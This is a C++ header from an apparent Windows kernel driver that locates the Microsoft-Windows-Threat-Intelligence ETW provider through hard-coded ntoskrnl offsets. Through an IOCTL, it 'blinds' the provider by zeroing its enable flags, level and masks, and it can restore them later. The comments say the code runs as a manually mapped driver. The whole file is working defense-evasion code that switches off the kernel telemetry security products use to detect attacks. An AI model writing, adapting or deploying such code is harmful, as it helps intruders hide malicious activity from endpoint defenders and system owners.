#pragma once
#ifndef VENICE_ETW_HPP
#define VENICE_ETW_HPP

#include <ntifs.h>
#include <stddef.h>
#include "helper.hpp"

//
// ============================================================
// P3-3 ETW-TI (Microsoft-Windows-Threat-Intelligence) blinding
//
// 0x913 ETW_QUERY : resolve EtwThreatIntProvRegHandle and report the
//                   provider registration state (GUID, IsEnabled, Level,
//                   EnableMask, GroupEnableMask, GroupEntry).
// 0x914 ETW_BLIND : Action 0 = disable the provider (IsEnabled/Level/
//                   EnableMask/GroupEnableMask/GroupEntry.IsEnabled -> 0,
//                   originals saved); Action 1 = restore the originals.
//
// Offsets are exact for ntoskrnl 10.0.26100.10248 (ntkrnlmp.pdb TPI):
//   EtwThreatIntProvRegHandle            RVA 0xEFFD78 (PVOID global)
//   _ETW_REG_ENTRY.GuidEntry             +0x020
//   _ETW_REG_ENTRY.GroupEntry            +0x028
//   _ETW_REG_ENTRY.EnableMask            +0x064 (uchar)
//   _ETW_REG_ENTRY.GroupEnableMask       +0x066 (uchar)
//   _ETW_GUID_ENTRY.Guid                 +0x028 (16 bytes)
//   _ETW_GUID_ENTRY.ProviderEnableInfo   +0x060 (_TRACE_ENABLE_INFO)
//   _ETW_GUID_ENTRY.Lock                 +0x298 (_EX_PUSH_LOCK)
//   _TRACE_ENABLE_INFO.IsEnabled         +0x000 (ushort)
//   _TRACE_ENABLE_INFO.Level             +0x004 (uchar)
//   _TRACE_ENABLE_INFO.MatchAnyKeyword   +0x010 (ulong64)
//   _TRACE_ENABLE_INFO.MatchAllKeyword   +0x018 (ulong64)
//
// Every pointer is validated (kernel range, GUID match) before a write;
// the mapped driver has no exception directory, so a bad dereference
// would bugcheck. Reads use MmCopyMemory (never raises).
// ============================================================
//

#define IOCTL_HELPER_ETW_QUERY \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x913, METHOD_BUFFERED, FILE_READ_ACCESS | FILE_WRITE_ACCESS)
#define IOCTL_HELPER_ETW_BLIND \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x914, METHOD_BUFFERED, FILE_READ_ACCESS | FILE_WRITE_ACCESS)

#define ETW_RVA_TI_PROV_REG_HANDLE 0xEFFD78ULL
#define ETW_REG_GUID_ENTRY_OFF 0x020UL
#define ETW_REG_GROUP_ENTRY_OFF 0x028UL
#define ETW_REG_ENABLE_MASK_OFF 0x064UL
#define ETW_REG_GROUP_ENABLE_MASK_OFF 0x066UL
#define ETW_GUID_GUID_OFF 0x028UL
#define ETW_GUID_PROVIDER_ENABLE_INFO_OFF 0x060UL
#define ETW_GUID_LOCK_OFF 0x298UL
#define ETW_ENABLE_ISENABLED_OFF 0x000UL
#define ETW_ENABLE_LEVEL_OFF 0x004UL
#define ETW_ENABLE_MATCHANY_OFF 0x010UL
#define ETW_ENABLE_MATCHALL_OFF 0x018UL

#pragma pack(push, 8)
typedef struct _ETW_QUERY_REQUEST
{
    ULONG Version;                 // in: 1
    ULONG Reserved;
    NTSTATUS ResultStatus;         // out
    ULONG Reserved2;
    ULONGLONG NtBase;              // out
    ULONGLONG RegHandleAddress;    // out: &EtwThreatIntProvRegHandle
    ULONGLONG RegEntry;            // out: *RegHandleAddress (_ETW_REG_ENTRY*)
    ULONGLONG GuidEntry;           // out: RegEntry->GuidEntry
    ULONGLONG GroupEntry;          // out: RegEntry->GroupEntry
    ULONGLONG ProviderEnableInfo;  // out: GuidEntry + 0x60
    ULONG IsEnabled;               // out: ProviderEnableInfo.IsEnabled (ushort)
    ULONG Level;                   // out: ProviderEnableInfo.Level (uchar)
    ULONG EnableMask;              // out: RegEntry.EnableMask (uchar)
    ULONG GroupEnableMask;         // out: RegEntry.GroupEnableMask (uchar)
    ULONG GroupIsEnabled;          // out: GroupEntry->ProviderEnableInfo.IsEnabled
    ULONG GuidMatched;             // out: 1 when Guid == Microsoft-Windows-Threat-Intelligence
    ULONGLONG MatchAnyKeyword;     // out
    ULONGLONG MatchAllKeyword;     // out
    UCHAR Guid[16];                // out: GuidEntry->Guid
} ETW_QUERY_REQUEST, *PETW_QUERY_REQUEST;

typedef struct _ETW_BLIND_REQUEST
{
    ULONG Action;                  // in: 0 = disable, 1 = restore
    ULONG Reserved;
    NTSTATUS ResultStatus;         // out
    ULONG Reserved2;
    ULONGLONG GuidEntry;           // out
    ULONG OldIsEnabled;            // out
    ULONG NewIsEnabled;            // out
    ULONG OldLevel;                // out
    ULONG NewLevel;                // out
    ULONG OldEnableMask;           // out
    ULONG NewEnableMask;           // out
    ULONG OldGroupEnableMask;      // out
    ULONG NewGroupEnableMask;      // out
    ULONG OldGroupIsEnabled;       // out
    ULONG NewGroupIsEnabled;       // out
    ULONG Reserved3;
} ETW_BLIND_REQUEST, *PETW_BLIND_REQUEST;
#pragma pack(pop)

static_assert(sizeof(ETW_QUERY_REQUEST) == 120, "etw query ABI");
static_assert(offsetof(ETW_QUERY_REQUEST, ResultStatus) == 8, "etw query status offset");
static_assert(sizeof(ETW_BLIND_REQUEST) == 72, "etw blind ABI");
static_assert(offsetof(ETW_BLIND_REQUEST, ResultStatus) == 8, "etw blind status offset");

namespace helper
{
    namespace etw
    {
        // Microsoft-Windows-Threat-Intelligence
        // {F4E1897C-BB5D-5668-F1D8-040F4D8DD344}
        inline const UCHAR* TiGuid()
        {
            static const UCHAR guid[16] = {
                0x7C, 0x89, 0xE1, 0xF4, 0x5D, 0xBB, 0x68, 0x56,
                0xF1, 0xD8, 0x04, 0x0F, 0x4D, 0x8D, 0xD3, 0x44
            };
            return guid;
        }

        struct BACKUP
        {
            ULONGLONG GuidEntry;
            ULONGLONG GroupEntry;
            USHORT IsEnabled;
            UCHAR Level;
            UCHAR EnableMask;
            UCHAR GroupEnableMask;
            USHORT GroupIsEnabled;
            ULONG Saved; // bit0: backup valid
        };

        inline BACKUP& Backup()
        {
            static BACKUP b = {};
            return b;
        }

        inline bool IsKernelPointer(ULONGLONG v)
        {
            return v >= 0xFFFF800000000000ULL;
        }

        inline bool ReadMem(ULONGLONG address, PVOID out, SIZE_T size)
        {
            MM_COPY_ADDRESS source = {};
            source.VirtualAddress = reinterpret_cast<PVOID>(address);
            SIZE_T copied = 0;
            NTSTATUS st = MmCopyMemory(out, source, size, MM_COPY_MEMORY_VIRTUAL, &copied);
            return NT_SUCCESS(st) && copied == size;
        }

        inline bool ResolveNt(ULONGLONG* nt_base, SIZE_T* nt_size)
        {
            SIZE_T size = 0;
            PVOID base = helper::process::terminate_thread_internal::ResolveNtImageBase(&size);
            if (!base || size <= ETW_RVA_TI_PROV_REG_HANDLE + sizeof(ULONGLONG)) return false;
            *nt_base = reinterpret_cast<ULONGLONG>(base);
            *nt_size = size;
            return true;
        }

        struct CHAIN
        {
            ULONGLONG NtBase;
            ULONGLONG RegHandleAddress;
            ULONGLONG RegEntry;
            ULONGLONG GuidEntry;
            ULONGLONG GroupEntry;
            USHORT IsEnabled;
            UCHAR Level;
            UCHAR EnableMask;
            UCHAR GroupEnableMask;
            USHORT GroupIsEnabled;
            ULONGLONG MatchAny;
            ULONGLONG MatchAll;
            UCHAR Guid[16];
            bool GuidMatched;
            bool GroupValid;
        };

        // Resolve and validate the ETW-TI provider chain. Never raises.
        inline NTSTATUS ResolveChain(CHAIN* c, bool require_guid)
        {
            RtlZeroMemory(c, sizeof(*c));
            SIZE_T nt_size = 0;
            if (!ResolveNt(&c->NtBase, &nt_size)) return STATUS_NOT_SUPPORTED;
            c->RegHandleAddress = c->NtBase + ETW_RVA_TI_PROV_REG_HANDLE;

            ULONGLONG reg_entry = 0;
            if (!ReadMem(c->RegHandleAddress, &reg_entry, sizeof(reg_entry))) return STATUS_UNSUCCESSFUL;
            c->RegEntry = reg_entry;
            if (!reg_entry) return STATUS_NOT_FOUND;
            if (!IsKernelPointer(reg_entry)) return STATUS_INVALID_PARAMETER;

            UCHAR reg[0x70] = {};
            if (!ReadMem(reg_entry, reg, sizeof(reg))) return STATUS_UNSUCCESSFUL;
            c->GuidEntry = *reinterpret_cast<const ULONGLONG*>(reg + ETW_REG_GUID_ENTRY_OFF);
            c->GroupEntry = *reinterpret_cast<const ULONGLONG*>(reg + ETW_REG_GROUP_ENTRY_OFF);
            c->EnableMask = reg[ETW_REG_ENABLE_MASK_OFF];
            c->GroupEnableMask = reg[ETW_REG_GROUP_ENABLE_MASK_OFF];
            if (!IsKernelPointer(c->GuidEntry)) return STATUS_INVALID_PARAMETER;

            UCHAR guid_entry[ETW_GUID_LOCK_OFF + 8] = {};
            if (!ReadMem(c->GuidEntry, guid_entry, sizeof(guid_entry))) return STATUS_UNSUCCESSFUL;
            RtlCopyMemory(c->Guid, guid_entry + ETW_GUID_GUID_OFF, sizeof(c->Guid));
            c->GuidMatched = (RtlCompareMemory(c->Guid, TiGuid(), 16) == 16);
            const UCHAR* pei = guid_entry + ETW_GUID_PROVIDER_ENABLE_INFO_OFF;
            c->IsEnabled = *reinterpret_cast<const USHORT*>(pei + ETW_ENABLE_ISENABLED_OFF);
            c->Level = pei[ETW_ENABLE_LEVEL_OFF];
            c->MatchAny = *reinterpret_cast<const ULONGLONG*>(pei + ETW_ENABLE_MATCHANY_OFF);
            c->MatchAll = *reinterpret_cast<const ULONGLONG*>(pei + ETW_ENABLE_MATCHALL_OFF);

            if (IsKernelPointer(c->GroupEntry))
            {
                USHORT group_enabled = 0;
                if (ReadMem(c->GroupEntry + ETW_GUID_PROVIDER_ENABLE_INFO_OFF, &group_enabled, sizeof(group_enabled)))
                {
                    c->GroupIsEnabled = group_enabled;
                    c->GroupValid = true;
                }
            }
            if (require_guid && !c->GuidMatched) return STATUS_OBJECT_TYPE_MISMATCH;
            return STATUS_SUCCESS;
        }

        inline NTSTATUS HandleQuery(ETW_QUERY_REQUEST* request)
        {
            if (!request) return STATUS_INVALID_PARAMETER;
            request->ResultStatus = STATUS_UNSUCCESSFUL;
            if (KeGetCurrentIrql() != PASSIVE_LEVEL) return STATUS_INVALID_DEVICE_STATE;
            if (request->Version != 1) return STATUS_INVALID_PARAMETER;

            CHAIN c = {};
            NTSTATUS st = ResolveChain(&c, false);
            request->NtBase = c.NtBase;
            request->RegHandleAddress = c.RegHandleAddress;
            request->RegEntry = c.RegEntry;
            request->GuidEntry = c.GuidEntry;
            request->GroupEntry = c.GroupEntry;
            request->ProviderEnableInfo = c.GuidEntry ? c.GuidEntry + ETW_GUID_PROVIDER_ENABLE_INFO_OFF : 0;
            request->IsEnabled = c.IsEnabled;
            request->Level = c.Level;
            request->EnableMask = c.EnableMask;
            request->GroupEnableMask = c.GroupEnableMask;
            request->GroupIsEnabled = c.GroupIsEnabled;
            request->GuidMatched = c.GuidMatched ? 1 : 0;
            request->MatchAnyKeyword = c.MatchAny;
            request->MatchAllKeyword = c.MatchAll;
            RtlCopyMemory(request->Guid, c.Guid, sizeof(request->Guid));
            request->ResultStatus = st;
            return st;
        }

        inline NTSTATUS HandleBlind(ETW_BLIND_REQUEST* request)
        {
            if (!request) return STATUS_INVALID_PARAMETER;
            request->ResultStatus = STATUS_UNSUCCESSFUL;
            if (KeGetCurrentIrql() != PASSIVE_LEVEL) return STATUS_INVALID_DEVICE_STATE;
            if (request->Action > 1) return STATUS_INVALID_PARAMETER;

            CHAIN c = {};
            NTSTATUS st = ResolveChain(&c, true);
            request->GuidEntry = c.GuidEntry;
            if (!NT_SUCCESS(st)) return st;

            auto& backup = Backup();
            const ULONGLONG lock_address = c.GuidEntry + ETW_GUID_LOCK_OFF;
            PEX_PUSH_LOCK lock = reinterpret_cast<PEX_PUSH_LOCK>(lock_address);

            if (request->Action == 0)
            {
                if (backup.Saved & 1) return STATUS_ALREADY_REGISTERED;
                request->OldIsEnabled = c.IsEnabled;
                request->OldLevel = c.Level;
                request->OldEnableMask = c.EnableMask;
                request->OldGroupEnableMask = c.GroupEnableMask;
                request->OldGroupIsEnabled = c.GroupIsEnabled;

                ExAcquirePushLockExclusiveEx(lock, 0);
                // ProviderEnableInfo.IsEnabled (ushort) and Level (uchar)
                *reinterpret_cast<volatile USHORT*>(c.GuidEntry + ETW_GUID_PROVIDER_ENABLE_INFO_OFF + ETW_ENABLE_ISENABLED_OFF) = 0;
                *reinterpret_cast<volatile UCHAR*>(c.GuidEntry + ETW_GUID_PROVIDER_ENABLE_INFO_OFF + ETW_ENABLE_LEVEL_OFF) = 0;
                // _ETW_REG_ENTRY.EnableMask / GroupEnableMask
                *reinterpret_cast<volatile UCHAR*>(c.RegEntry + ETW_REG_ENABLE_MASK_OFF) = 0;
                *reinterpret_cast<volatile UCHAR*>(c.RegEntry + ETW_REG_GROUP_ENABLE_MASK_OFF) = 0;
                if (c.GroupValid)
                    *reinterpret_cast<volatile USHORT*>(c.GroupEntry + ETW_GUID_PROVIDER_ENABLE_INFO_OFF + ETW_ENABLE_ISENABLED_OFF) = 0;
                ExReleasePushLockExclusiveEx(lock, 0);

                backup.GuidEntry = c.GuidEntry;
                backup.GroupEntry = c.GroupValid ? c.GroupEntry : 0;
                backup.IsEnabled = c.IsEnabled;
                backup.Level = c.Level;
                backup.EnableMask = c.EnableMask;
                backup.GroupEnableMask = c.GroupEnableMask;
                backup.GroupIsEnabled = c.GroupIsEnabled;
                backup.Saved = 1;

                CHAIN after = {};
                if (NT_SUCCESS(ResolveChain(&after, true)))
                {
                    request->NewIsEnabled = after.IsEnabled;
                    request->NewLevel = after.Level;
                    request->NewEnableMask = after.EnableMask;
                    request->NewGroupEnableMask = after.GroupEnableMask;
                    request->NewGroupIsEnabled = after.GroupIsEnabled;
                }
                request->ResultStatus = STATUS_SUCCESS;
                return STATUS_SUCCESS;
            }

            // Action 1: restore the saved state.
            if (!(backup.Saved & 1)) return STATUS_NOT_FOUND;
            if (backup.GuidEntry != c.GuidEntry) return STATUS_INVALID_DEVICE_STATE;
            request->OldIsEnabled = c.IsEnabled;
            request->OldLevel = c.Level;
            request->OldEnableMask = c.EnableMask;
            request->OldGroupEnableMask = c.GroupEnableMask;
            request->OldGroupIsEnabled = c.GroupIsEnabled;

            ExAcquirePushLockExclusiveEx(lock, 0);
            *reinterpret_cast<volatile USHORT*>(c.GuidEntry + ETW_GUID_PROVIDER_ENABLE_INFO_OFF + ETW_ENABLE_ISENABLED_OFF) = backup.IsEnabled;
            *reinterpret_cast<volatile UCHAR*>(c.GuidEntry + ETW_GUID_PROVIDER_ENABLE_INFO_OFF + ETW_ENABLE_LEVEL_OFF) = backup.Level;
            *reinterpret_cast<volatile UCHAR*>(c.RegEntry + ETW_REG_ENABLE_MASK_OFF) = backup.EnableMask;
            *reinterpret_cast<volatile UCHAR*>(c.RegEntry + ETW_REG_GROUP_ENABLE_MASK_OFF) = backup.GroupEnableMask;
            if (backup.GroupEntry)
                *reinterpret_cast<volatile USHORT*>(backup.GroupEntry + ETW_GUID_PROVIDER_ENABLE_INFO_OFF + ETW_ENABLE_ISENABLED_OFF) = backup.GroupIsEnabled;
            ExReleasePushLockExclusiveEx(lock, 0);
            backup.Saved = 0;

            CHAIN after = {};
            if (NT_SUCCESS(ResolveChain(&after, true)))
            {
                request->NewIsEnabled = after.IsEnabled;
                request->NewLevel = after.Level;
                request->NewEnableMask = after.EnableMask;
                request->NewGroupEnableMask = after.GroupEnableMask;
                request->NewGroupIsEnabled = after.GroupIsEnabled;
            }
            request->ResultStatus = STATUS_SUCCESS;
            return STATUS_SUCCESS;
        }
    }
}

#endif
